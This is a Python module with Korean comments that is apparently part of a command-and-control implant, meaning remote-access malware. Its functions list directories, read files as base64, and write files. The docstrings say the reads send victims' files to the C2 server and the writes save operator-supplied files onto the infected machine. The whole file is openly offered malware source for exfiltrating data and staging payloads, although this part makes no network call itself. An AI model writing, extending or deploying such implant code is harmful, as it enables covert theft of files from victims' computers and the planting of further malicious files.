"""파일 조작: 목록, 읽기, 다운로드, 업로드."""
import os
import base64
from typing import List, Dict


def list_dir(path: str) -> List[Dict]:
    """디렉토리 목록."""
    if not os.path.isabs(path):
        path = os.path.join(os.path.expanduser("~"), path)
    out = []
    try:
        for entry in os.scandir(path):
            out.append({
                "name": entry.name,
                "is_dir": entry.is_dir(),
                "size": entry.stat().st_size if not entry.is_dir() else 0,
                "mtime": entry.stat().st_mtime,
            })
    except Exception as e:
        return [{"error": str(e)}]
    return out


def read_file(path: str, max_size: int = 10 * 1024 * 1024) -> Dict:
    """파일 읽기 (base64)."""
    if not os.path.isabs(path):
        path = os.path.join(os.path.expanduser("~"), path)
    try:
        size = os.path.getsize(path)
        if size > max_size:
            return {"error": f"file too large: {size} > {max_size}"}
        with open(path, "rb") as f:
            data = f.read()
        return {
            "name": os.path.basename(path),
            "size": size,
            "data_b64": base64.b64encode(data).decode(),
        }
    except Exception as e:
        return {"error": str(e)}


def download_file(path: str) -> Dict:
    """파일 다운로드 (C2로 전송)."""
    return read_file(path)


def upload_file(name: str, data_b64: str, dest_dir: str = "") -> Dict:
    """C2에서 파일 다운로드 (임플란트에 저장)."""
    dest = dest_dir or os.path.expanduser("~")
    dest = os.path.join(dest, name)
    try:
        data = base64.b64decode(data_b64)
        with open(dest, "wb") as f:
            f.write(data)
        return {"ok": True, "path": dest, "size": len(data)}
    except Exception as e:
        return {"error": str(e)}
